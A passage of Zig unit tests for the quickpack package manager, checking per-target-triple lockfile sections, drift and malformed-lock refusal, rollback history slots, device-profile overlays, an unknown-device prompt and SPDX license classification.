        \\  turbonax:
        \\    source: path
        \\    path: {s}/turbonax
        \\    endpoints: [metal]
        \\
    , .{ pkgs_root, pkgs_root, pkgs_root });
    defer alloc.free(app_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer m.deinit();

    const metal_triple: manifest.TargetTriple = .{ .backend = "metal", .os = "macos", .arch = "arm64" };
    const cuda_triple: manifest.TargetTriple = .{ .backend = "cuda", .os = "linux", .arch = "x86_64" };
    const cpu_triple: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const store_m = try std.fmt.allocPrint(alloc, "{s}/store_m", .{root});
    defer alloc.free(store_m);
    const n_m = try fetcher.installManifestDeps(alloc, io, &m, &lf, &.{}, "metal", .{
        .store_root = store_m,
        .target_triple = metal_triple,
    });
    try std.testing.expectEqual(@as(usize, 4), n_m);
    try std.testing.expectEqual(@as(usize, 1), lf.sections.items.len);
    const sec_m = lf.findSectionMut("metal/macos/arm64").?;
    try std.testing.expectEqual(@as(usize, 2), sec_m.provided_backends.items.len);
    const empty_recipes = try resolution.prepare(&m);
    sec_m.resolution = try sec_m.fingerprint(alloc, &m, false, empty_recipes);

    // Add cuda/linux/x86_64 section -> preserves metal/macos/arm64 verbatim (R8).
    const store_c = try std.fmt.allocPrint(alloc, "{s}/store_c", .{root});
    defer alloc.free(store_c);
    const n_c = try fetcher.installManifestDeps(alloc, io, &m, &lf, &.{}, "cuda", .{
        .store_root = store_c,
        .target_triple = cuda_triple,
    });
    try std.testing.expectEqual(@as(usize, 2), n_c);
    try std.testing.expectEqual(@as(usize, 2), lf.sections.items.len);
    const sec_c = lf.findSectionMut("cuda/linux/x86_64").?;
    try std.testing.expect(sec_c.findEntry("turbonax") == null);
    try std.testing.expect(sec_c.findEntry("trans_metal") == null);
    try std.testing.expect(sec_c.findEntry("common") != null);
    try std.testing.expect(sec_c.findEntry("parent") != null);
    sec_c.resolution = try sec_c.fingerprint(alloc, &m, false, empty_recipes);

    // Serialized v4 omits all removed per-device fields and `license:`.
    const dual_yaml = try lf.serialize(alloc);
    defer alloc.free(dual_yaml);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "device_id:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "device_origin:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "gpu_family:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "chip:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "matched_targets:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "attested_features:") == null);
    try std.testing.expect(std.mem.indexOf(u8, dual_yaml, "license:") == null);

    var lf_rt = try manifest.Lockfile.decodeForReader(alloc, dual_yaml);
    defer lf_rt.deinit();
    try std.testing.expectEqual(@as(usize, 2), lf_rt.sections.items.len);

    // Check fingerprint on metal and cuda triples; missing cpu triple fails with NoSectionForBackend.
    const fm_m = try resolution.checkFingerprint(&lf_rt, &m, metal_triple, false, "qpk verify");
    try std.testing.expectEqual(@as(usize, 4), fm_m.section.entries.items.len);
    const fm_c = try resolution.checkFingerprint(&lf_rt, &m, cuda_triple, false, "qpk verify");
    try std.testing.expectEqual(@as(usize, 2), fm_c.section.entries.items.len);
    try std.testing.expectError(
        error.NoSectionForBackend,
        resolution.checkFingerprint(&lf_rt, &m, cpu_triple, false, "qpk verify"),
    );

    // 4. Editing quickpack.yaml triggers ResolutionDrift.
    const edited_yaml = try std.mem.replaceOwned(u8, alloc, app_yaml, "version: 0.1.0", "version: 0.1.1");
    defer alloc.free(edited_yaml);
    var m_edited = try manifest.Manifest.parseFromYaml(alloc, edited_yaml);
    defer m_edited.deinit();
    try std.testing.expectError(
        error.ResolutionDrift,
        resolution.checkFingerprint(&lf_rt, &m_edited, metal_triple, false, "qpk verify"),
    );

    // 5. Legacy v3 lockfile fails closed with LegacyLockfile; earlier-v4 lock fails with LockFromEarlierQpk on readers
    //    and drops all old sections on writers (R1).
    var lf_v3 = try manifest.Lockfile.decodeForReader(alloc, "version: 3\nresolution: null\npackages: {}\n");
    defer lf_v3.deinit();
    try std.testing.expectEqual(@as(?u8, 3), lf_v3.legacy_version);
    try std.testing.expectError(
        error.LegacyLockfile,
        resolution.checkFingerprint(&lf_v3, &m, metal_triple, false, "qpk verify"),
    );
    const earlier_v4_yaml =
        \\version: 4
        \\sections:
        \\  metal/macos/arm64+kernels:turbonax@111111111111:
        \\    backend: metal
        \\    os: macos
        \\    arch: arm64
        \\    gpu_family: apple10
        \\    packages: {}
        \\  cuda/linux/x86_64:
        \\    backend: cuda
        \\    os: linux
        \\    arch: x86_64
        \\    packages: {}
        \\
    ;
    try std.testing.expectError(
        error.LockFromEarlierQpk,
        lock_reader.parseBytes(alloc, earlier_v4_yaml, lock_reader.policyFor(.verify, .{ .scope = null })),
    );
    try std.testing.expectError(
        error.LockFromEarlierQpk,
        lock_reader.parseBytes(alloc, earlier_v4_yaml, lock_reader.policyFor(.install_locked, .{ .scope = null })),
    );
    var rw_lf = try lock_reader.parseBytes(alloc, earlier_v4_yaml, lock_reader.policyFor(.lock, .{ .scope = null }));
    defer rw_lf.deinit();
    try std.testing.expectEqual(@as(usize, 0), rw_lf.sections.items.len);
    try std.testing.expectEqual(@as(usize, 2), rw_lf.earlier_v4_dropped_sections);
    try std.testing.expectEqual(@as(usize, 2), rw_lf.earlier_v4_dropped_triples.items.len);

    // 6. The build permit binds triple section_key + identity + build_cmd (user-global across projects, #1271).
    const no_patches: []const manifest.LockedPatch = &.{};
    const no_overlay: ?*const adapter.AdapterOverlay = null;
    const p1 = approval.digest("/usr/bin:/bin", "pkg", "zig build", "src1", "prep1", "id-commit-1", "metal", "metal/macos/arm64", no_overlay, no_patches);
    const p2 = approval.digest("/usr/bin:/bin", "pkg", "zig build", "src1", "prep1", "id-commit-1", "cuda", "cuda/linux/x86_64", no_overlay, no_patches);
    const p3 = approval.digest("/usr/bin:/bin", "pkg", "zig build", "src1", "prep1", "id-commit-2", "metal", "metal/macos/arm64", no_overlay, no_patches);
    const p4 = approval.digest("/usr/bin:/bin", "pkg", "zig build -Dopt=1", "src1", "prep1", "id-commit-1", "metal", "metal/macos/arm64", no_overlay, no_patches);
    try std.testing.expect(!std.mem.eql(u8, &p1, &p2));
    try std.testing.expect(!std.mem.eql(u8, &p1, &p3));
    try std.testing.expect(!std.mem.eql(u8, &p1, &p4));

    // 7. F4: wrapper shims remain retired; D2(a) refuses `license:` in v4.
    comptime {
        const expected_fp_sig: *const fn (*const manifest.LockSection, std.mem.Allocator, *const manifest.Manifest, bool, [32]u8, bool) anyerror![64]u8 = &manifest.LockSection.fingerprintOrder;
        _ = expected_fp_sig;
        if (@hasDecl(manifest.Lockfile, "fingerprintOrder")) @compileError("Lockfile.fingerprintOrder wrapper shim must be retired");
        if (@hasDecl(manifest.Lockfile, "fingerprintSectionOrder")) @compileError("Lockfile.fingerprintSectionOrder wrapper shim must be retired");
    }
    {
        const bad_v4_lic = try std.mem.replaceOwned(u8, alloc, dual_yaml, "        kind: libs\n", "        kind: libs\n        license: MIT\n");
        defer alloc.free(bad_v4_lic);
        try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, bad_v4_lic));
    }
}

test "#953 §7.4 & §7.10: sectionFor selects triple without .quickpack/, and rollback works on multi-section metal+cpu locks" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const resolution = @import("resolution.zig");
    const lookup = @import("lookup.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const old_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(old_cwd);
    const old_cwd_z = try std.fmt.allocPrintSentinel(alloc, "{s}", .{old_cwd}, 0);
    defer alloc.free(old_cwd_z);
    const tmp_abs = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(tmp_abs);
    const tmp_abs_z = try std.fmt.allocPrintSentinel(alloc, "{s}", .{tmp_abs}, 0);
    defer alloc.free(tmp_abs_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(tmp_abs_z.ptr));
    defer _ = std.c.chdir(old_cwd_z.ptr);

    try tmp.dir.createDirPath(io, "pkgs/metal_only");
    try tmp.dir.writeFile(io, .{ .sub_path = "pkgs/metal_only/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkgs/metal_only/data.txt", .data = "v1\n" });
    try tmp.dir.createDirPath(io, "pkgs/common_pkg");
    try tmp.dir.writeFile(io, .{ .sub_path = "pkgs/common_pkg/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkgs/common_pkg/data.txt", .data = "common-v1\n" });
    try tmp.dir.writeFile(io, .{
        .sub_path = "quickpack.yaml",
        .data =
        \\package:
        \\  name: triple-app
        \\  version: 0.1.0
        \\libs:
        \\  common_pkg:
        \\    source: path
        \\    path: pkgs/common_pkg
        \\kernels:
        \\  metal_only:
        \\    source: path
        \\    path: pkgs/metal_only
        \\    endpoints: [metal]
        \\
        ,
    });

    const m_txt = try std.Io.Dir.cwd().readFileAlloc(io, "quickpack.yaml", alloc, .limited(64 * 1024));
    defer alloc.free(m_txt);
    var m = try manifest.Manifest.parseFromYaml(alloc, m_txt);
    defer m.deinit();

    const metal_triple: manifest.TargetTriple = .{ .backend = "metal", .os = "macos", .arch = "arm64" };
    const cpu_triple: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };
    const cuda_triple: manifest.TargetTriple = .{ .backend = "cuda", .os = "linux", .arch = "x86_64" };

    // 1. Install metal then cpu -> dual-section lock with metal/macos/arm64 + cpu/macos/arm64.
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const inputs = try resolution.prepare(&m);
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "metal", .{
        .allow_resolution = true,
        .target_triple = metal_triple,
        .inputs_digest = inputs,
    });
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{
        .allow_resolution = true,
        .target_triple = cpu_triple,
        .inputs_digest = inputs,
    });
    try std.testing.expectEqual(@as(usize, 2), lf.sections.items.len);

    // 2. Rollback from cpu back to previous metal generation succeeds on multi-section lock (§7.10).
    try fetcher.rollback(alloc, io, .{}, null);
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/kernels/metal_only/data.txt", .{});

    // 3. Re-install cpu so dual lock is on disk, then delete `.quickpack/` and verify BOTH
    //    `resolution.checkFingerprint` AND `lookup.checkLock` select by triple WITHOUT `.quickpack/` (§7.4).
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{
        .allow_resolution = true,
        .target_triple = cpu_triple,
        .inputs_digest = inputs,
    });
    try std.Io.Dir.cwd().deleteTree(io, ".quickpack");

    const fm_m = try resolution.checkFingerprint(&lf, &m, metal_triple, null, "qpk verify");
    try std.testing.expectEqualStrings("metal/macos/arm64", fm_m.section.key);
    var lk_m = try lookup.checkLock(alloc, io, ".", metal_triple);
    defer lk_m.deinit(alloc);
    try std.testing.expectEqualStrings("metal/macos/arm64", lk_m.section_key);

    const fm_c = try resolution.checkFingerprint(&lf, &m, cpu_triple, null, "qpk verify");
    try std.testing.expectEqualStrings("cpu/macos/arm64", fm_c.section.key);
    var lk_c = try lookup.checkLock(alloc, io, ".", cpu_triple);
    defer lk_c.deinit(alloc);
    try std.testing.expectEqualStrings("cpu/macos/arm64", lk_c.section_key);

    try std.testing.expectError(
        error.NoSectionForBackend,
        resolution.checkFingerprint(&lf, &m, cuda_triple, null, "qpk verify"),
    );
    try std.testing.expectError(
        error.LockSectionMissing,
        lookup.checkLock(alloc, io, ".", cuda_triple),
    );
}

test "#822: declared profile without endpoints: settles to cpu when provided and refuses before staging otherwise" {
    const alloc = std.testing.allocator;
    var empty_dp: quickdevice.DeviceProfile = .{
        .schema_version = 1,
        .device_id = "unknown",
    };

    // 1. When package provides `cpu`, resolves cleanly to `cpu` (.cpu_fallback) rather than "".
    const res_cpu = try devmatch.resolveBackend(
        alloc,
        .{},
        null,
        &empty_dp,
        .{ .provided = &.{ "metal", "cpu" } },
        null,
    );
    try std.testing.expectEqualStrings("cpu", res_cpu.backend);
    try std.testing.expectEqual(quickdevice.SelectionRule.cpu_fallback, res_cpu.rule);

    // 2. When package does NOT provide `cpu`, refuses up front with NoUsableBackend naming `endpoints:`.
    var choice: quickdevice.BackendChoicePrompt = .{};
    defer choice.deinit(alloc);
    try std.testing.expectError(
        error.NoUsableBackend,
        devmatch.resolveBackend(
            alloc,
            .{},
            null,
            &empty_dp,
            .{ .provided = &.{"metal"} },
            &choice,
        ),
    );
    try std.testing.expect(choice.message.len > 0);
    try std.testing.expect(std.mem.indexOf(u8, choice.message, "endpoints:") != null);
}

test "lockreader-class DRIFT: installTransactional refuses malformed quickpack.lock with LockfileMalformed" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);

    const prev_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(prev_cwd);
    const prev_cwd_z = try alloc.dupeSentinel(u8, prev_cwd, 0);
    defer alloc.free(prev_cwd_z);

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(prev_cwd_z.ptr);

    const cwd = std.Io.Dir.cwd();
    try cwd.createDirPath(io, "upstream");
    try cwd.writeFile(io, .{
        .sub_path = "upstream/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v1\n" });

    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: drift-install
        \\  version: 0.1.0
        \\libs:
        \\  fixture:
        \\    source: path
        \\    path: upstream
        \\
    );
    defer m.deinit();

    // Plant a malformed quickpack.lock on disk before calling installTransactional directly.
    try cwd.writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 99\npackages: {}\n",
    });

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    try std.testing.expectError(
        error.LockfileMalformed,
        fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } }),
    );
}

test "lockreader-class DRIFT: rollback refuses malformed history-slot lock with PreviousDamaged" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);

    const prev_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(prev_cwd);
    const prev_cwd_z = try alloc.dupeSentinel(u8, prev_cwd, 0);
    defer alloc.free(prev_cwd_z);

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(prev_cwd_z.ptr);

    const cwd = std.Io.Dir.cwd();
    try cwd.createDirPath(io, "upstream");
    try cwd.writeFile(io, .{
        .sub_path = "upstream/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v1\n" });

    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: drift-rollback
        \\  version: 0.1.0
        \\libs:
        \\  fixture:
        \\    source: path
        \\    path: upstream
        \\
    );
    defer m.deinit();

    // Two installs create a valid rollback history slot.
    {
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } });
    }
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v2\n" });
    {
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } });
    }

    // The slot's own `lock` file does not decide what rollback restores (#1801). A broken lock inside
    // the slot's store makes the slot damaged, so rollback refuses it.
    const slot_id = try cwd.readFileAlloc(io, ".quickpack/.qpk-previous", alloc, .limited(128));
    defer alloc.free(slot_id);
    const slot_lock_path = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/store/.qpk-lock", .{slot_id});
    defer alloc.free(slot_lock_path);
    const good = try cwd.readFileAlloc(io, slot_lock_path, alloc, .limited(1024 * 1024));
    defer alloc.free(good);
    try cwd.writeFile(io, .{ .sub_path = slot_lock_path, .data = "version: 99\npackages: {}\n" });
    try std.testing.expectError(error.PreviousDamaged, fetcher.rollback(alloc, io, .{}, null));

    // The same with a digest that fits the broken lock.
    const slot_store = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/store", .{slot_id});
    defer alloc.free(slot_store);
    const hash = try fetcher.sha256Path(alloc, slot_store);
    const digest = try manifest.formatTreeDigestV2(alloc, &hash);
    defer alloc.free(digest);
    const digest_path = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/digest", .{slot_id});
    defer alloc.free(digest_path);
    const good_digest = try cwd.readFileAlloc(io, digest_path, alloc, .limited(1024));
    defer alloc.free(good_digest);
    try cwd.writeFile(io, .{ .sub_path = digest_path, .data = digest });
    try std.testing.expectError(error.PreviousDamaged, fetcher.rollback(alloc, io, .{}, null));

    const slot_file = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/lock", .{slot_id});
    defer alloc.free(slot_file);
    try cwd.writeFile(io, .{ .sub_path = slot_lock_path, .data = good });
    try cwd.writeFile(io, .{ .sub_path = digest_path, .data = good_digest });
    try cwd.writeFile(io, .{ .sub_path = slot_file, .data = "version: 99\npackages: {}\n" });
    try fetcher.rollback(alloc, io, .{}, null);
    const data = try cwd.readFileAlloc(io, ".quickpack/libs/fixture/data", alloc, .limited(64));
    defer alloc.free(data);
    try std.testing.expectEqualStrings("v1\n", data);
}

test "declaration: QPK_RUNTIME_LIB is reserved against recipe env overrides (R4/D5)" {
    try std.testing.expect(declaration.isReservedKey(declaration.QPK_RUNTIME_LIB_VAR));
    try std.testing.expectError(
        error.ReservedOutputKey,
        declaration.checkNotReservedKey(declaration.QPK_RUNTIME_LIB_VAR, "adapter env", "test.yaml"),
    );
}

test "#306 slice A: qpk local overlay enforces narrow-only capacities while --device preserves profile_path planning" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const qd = @import("quickdevice");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Offline --device <file> planning preserves profile_path and marks standalone = true (N7/N8).
    try tmp.dir.writeFile(io, .{
        .sub_path = "plan-target.yaml",
        .data =
        \\schema_version: 1
        \\device_id: offline-rtx-5090
        \\vendor: nvidia
        \\arch: x86_64
        \\os: linux
        \\gpu_family: sm_100
        \\page_size: 4096
        \\total_memory_bytes: 34359738368
        \\max_buffer_bytes: 34359738368
        \\recommended_working_set_bytes: 30064771072
        \\vram_gb: 32
        \\endpoints: [cuda, cpu]
        \\
        ,
    });
    const plan_path = try std.fmt.allocPrint(alloc, "{s}/plan-target.yaml", .{root});
    defer alloc.free(plan_path);

    var planned: recipe.OwnedHostProbe = .{ .endpoint = try alloc.dupe(u8, "default") };
    defer planned.deinit(alloc);
    try recipe.loadDeviceProfileFile(alloc, io, plan_path, &planned, true, &.{ "cuda", "cpu" });
    try std.testing.expectEqualStrings(plan_path, planned.profile_path.?);
    try std.testing.expect(planned.device_profile.standalone);
    try std.testing.expectEqual(@as(u64, 4096), planned.device_profile.page_size);
    try std.testing.expectEqual(@as(u64, 34359738368), planned.device_profile.total_memory_bytes);
    try std.testing.expectEqual(@as(u64, 30064771072), planned.device_profile.recommended_working_set_bytes);

    // 2. Local ./quickdevice.yaml overlay: widening working set or overriding page_size fails;
    //    strictly narrowing recommended_working_set_bytes keeps probe origin and records narrowed_by.
    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    var base = try recipe.detectHostProbeWithIoAlloc(alloc, io, null, null, .{});
    defer base.deinit(alloc);
    try std.testing.expect(!base.device_profile.standalone);
    try std.testing.expectEqual(qd.hostPageSize(), base.device_profile.page_size);

    try tmp.dir.writeFile(io, .{
        .sub_path = "quickdevice.yaml",
        .data = "schema_version: 1\nrecommended_working_set_bytes: 999999999999999\n",
    });
    try std.testing.expectError(error.UntrustedOverlayElevation, recipe.detectHostProbeWithIoAlloc(alloc, io, null, null, .{}));

    if (base.device_profile.present(.recommended_working_set_bytes) and base.device_profile.recommended_working_set_bytes > 4096) {
        const half_ws = base.device_profile.recommended_working_set_bytes / 2;
        const orig_ws_origin = base.device_profile.getOrigin(.recommended_working_set_bytes);
        const narrow_yaml = try std.fmt.allocPrint(alloc, "schema_version: 1\nrecommended_working_set_bytes: {d}\n", .{half_ws});
        defer alloc.free(narrow_yaml);
        try tmp.dir.writeFile(io, .{ .sub_path = "quickdevice.yaml", .data = narrow_yaml });

        var narrowed = try recipe.detectHostProbeWithIoAlloc(alloc, io, null, null, .{});
        defer narrowed.deinit(alloc);
        try std.testing.expect(!narrowed.device_profile.standalone);
        try std.testing.expectEqual(half_ws, narrowed.device_profile.recommended_working_set_bytes);
        try std.testing.expectEqual(orig_ws_origin, narrowed.device_profile.getOrigin(.recommended_working_set_bytes));
        try std.testing.expectEqual(qd.Origin.project, narrowed.device_profile.narrowed_by.recommended_working_set_bytes);
    }
}

test "#953 R5: profileOsName and profileArchName refuse .unknown without host fallback" {
    const target_context = @import("target_context.zig");
    var p: quickdevice.DeviceProfile = .{};
    try std.testing.expectError(error.UnknownTargetTriple, target_context.profileOsName(&p));
    try std.testing.expectError(error.UnknownTargetTriple, target_context.profileArchName(&p));
    p.os = .linux;
    p.arch = .x86_64;
    try std.testing.expectEqualStrings("linux", try target_context.profileOsName(&p));
    try std.testing.expectEqualStrings("x86_64", try target_context.profileArchName(&p));
}

test "unknown-device prompt: non-TTY refuses with list+commands, TTY picks row 2 without saving, matching precedes unsupported" {
    const target_context = @import("target_context.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const proj_dir = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(proj_dir);

    // Seed an incompatible CUDA recipe without os/arch (like repo's recipes/cuda/sm86-rtx-3090.yaml).
    try tmp.dir.createDirPath(io, "recipes/cuda");
    try tmp.dir.writeFile(io, .{
        .sub_path = "recipes/cuda/sm86-rtx-3090.yaml",
        .data =
        \\recipe:
        \\  schema: 2
        \\target:
        \\  vendor: nvidia
        \\  chip: "NVIDIA GeForce RTX 3090"
        \\  gpu_family: sm86
        \\
        ,
    });

    const h100_entry = quickdevice.probe.findCatalogEntryById("nvidia-h100").?;
    var h100_prof = try quickdevice.probe.catalogEntryToProfile(alloc, h100_entry);
    defer h100_prof.deinit(alloc);
    try std.testing.expectEqual(quickdevice.Os.unknown, h100_prof.os);
    try std.testing.expectEqual(quickdevice.Arch.unknown, h100_prof.arch);

    var decl_id: declaration.Declaration = .{
        .device = .{ .id = try alloc.dupe(u8, "nvidia-h100") },
    };
    defer decl_id.deinit(alloc);

    // 1. Non-TTY with no lock: returns UnknownTargetTriple, lists platform table rows + sm86 note + exact declare commands.
    {
        var r = std.Io.Reader.fixed("");
        var aw: std.Io.Writer.Allocating = .init(alloc);
        defer aw.deinit();
        try std.testing.expectError(
            error.UnknownTargetTriple,
            target_context.resolveUnknownTripleWithIo(alloc, io, tmp.dir.handle, proj_dir, &decl_id, &h100_prof, "cuda", &r, &aw.writer, false),
        );
        const out = aw.written();
        try std.testing.expect(std.mem.indexOf(u8, out, "cuda/linux/x86_64") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "cuda/linux/arm64") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "no recipe (unsupported)") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "recipe: sm86-rtx-3090") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "does not match this device: unsupported") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "quickdevice declare --file nvidia-h100-linux-x86_64.yaml --device-id nvidia-h100 --os linux --arch x86_64") != null);
        try std.testing.expect(std.mem.indexOf(u8, out, "quickdevice declare --file nvidia-h100-linux-arm64.yaml --device-id nvidia-h100 --os linux --arch arm64") != null);
    }

    // 2. TTY: bare Enter repeats prompt without picking row 1; explicit "2" returns cuda/linux/arm64 and saves nothing.
    {
        var r1 = std.Io.Reader.fixed("\n2\n");
        var aw1: std.Io.Writer.Allocating = .init(alloc);
        defer aw1.deinit();
        const p1 = try target_context.resolveUnknownTripleWithIo(alloc, io, tmp.dir.handle, proj_dir, &decl_id, &h100_prof, "cuda", &r1, &aw1.writer, true);
        try std.testing.expectEqualStrings("linux", p1.os);
        try std.testing.expectEqualStrings("arm64", p1.arch);
        try std.testing.expect(std.mem.indexOf(u8, aw1.written(), "(default)") == null);
        try std.testing.expect(std.mem.indexOf(u8, aw1.written(), "Pick [1-2]: ") != null);
        try std.testing.expect(std.mem.indexOf(u8, aw1.written(), "Please enter a number between 1 and 2.\n") != null);

        var r2 = std.Io.Reader.fixed("1\n");
        var aw2: std.Io.Writer.Allocating = .init(alloc);
        defer aw2.deinit();
        const p2 = try target_context.resolveUnknownTripleWithIo(alloc, io, tmp.dir.handle, proj_dir, &decl_id, &h100_prof, "cuda", &r2, &aw2.writer, true);
        try std.testing.expectEqualStrings("linux", p2.os);
        try std.testing.expectEqualStrings("x86_64", p2.arch);
        try std.testing.expect(std.mem.indexOf(u8, aw2.written(), "Pick [1-2]: ") != null);
    }

    // 3. With a lock section for cuda/linux/arm64, that matching row precedes unsupported cuda/linux/x86_64.
    try tmp.dir.writeFile(io, .{
        .sub_path = "quickpack.lock",
        .data =
        \\version: 4
        \\sections:
        \\  cuda/linux/arm64:
        \\    backend: cuda
        \\    os: linux
        \\    arch: arm64
        \\    provided_backends: [cuda]
        \\    resolution: null
        \\    packages: {}
        \\
        ,
    });
    {
        var plan = try target_context.buildTargetChoicePlan(alloc, io, tmp.dir.handle, proj_dir, &h100_prof, "cuda");
        defer plan.deinit(alloc);
        try std.testing.expectEqual(@as(usize, 2), plan.rows.len);
        try std.testing.expect(plan.rows[0].matching);
        try std.testing.expectEqualStrings("cuda/linux/arm64", plan.rows[0].label);
        try std.testing.expectEqualStrings("in your lock", plan.rows[0].detail);
        try std.testing.expect(!plan.rows[1].matching);
        try std.testing.expectEqualStrings("cuda/linux/x86_64", plan.rows[1].label);
        try std.testing.expectEqualStrings("no recipe (unsupported)", plan.rows[1].detail);
        try std.testing.expectEqual(@as(usize, 1), plan.notes.len);
        try std.testing.expectEqualStrings("recipe: sm86-rtx-3090", plan.notes[0].label);
    }

    // 4. Profile file without os/arch emits --file <path> --os ... --arch ... declare command.
    var decl_file: declaration.Declaration = .{
        .device = .{ .file = try alloc.dupe(u8, "my-gpu.yaml") },
    };
    defer decl_file.deinit(alloc);
    {
        var r = std.Io.Reader.fixed("");
        var aw: std.Io.Writer.Allocating = .init(alloc);
        defer aw.deinit();
        try std.testing.expectError(
            error.UnknownTargetTriple,
            target_context.resolveUnknownTripleWithIo(alloc, io, tmp.dir.handle, proj_dir, &decl_file, &h100_prof, "cuda", &r, &aw.writer, false),
        );
        try std.testing.expect(std.mem.indexOf(u8, aw.written(), "quickdevice declare --file my-gpu.yaml --os linux --arch arm64") != null);
    }
}

test "#953 §1: DependencyTargetUnsupported fires directly after expectOnly even with invalid kind" {
    const alloc = std.testing.allocator;
    const bad_yaml =
        \\package:
        \\  name: bad-target-and-kind
        \\  version: 0.1.0
        \\libs:
        \\  foo:
        \\    kind: bogus_kind_value
        \\    source: path
        \\    path: ./foo
        \\    target:
        \\      gpu_family: apple10
        \\
    ;
    try std.testing.expectError(error.DependencyTargetUnsupported, manifest.Manifest.parseFromYaml(alloc, bad_yaml));
}

test "quickpack.license (#1021): SPDX expression parser honors parens, AND>OR precedence, WITH exceptions, and fails closed" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    // 1. Exact #1021 repro: `(MIT OR Apache-2.0) AND GPL-3.0-only` MUST classify as strong_copyleft
    //    and be refused both under default policy and under `deny: [GPL-3.0]`.
    try std.testing.expectEqual(
        license.LicenseCategory.strong_copyleft,
        license.classifySpdx("(MIT OR Apache-2.0) AND GPL-3.0-only"),
    );

    var m_deny = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: spdx-deny-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: [GPL-3.0]
        \\
    );
    defer m_deny.deinit();
    const deny_pol = &m_deny.license_policy.?;
    try std.testing.expect(deny_pol.isExplicitlyDenied("(MIT OR Apache-2.0) AND GPL-3.0-only"));
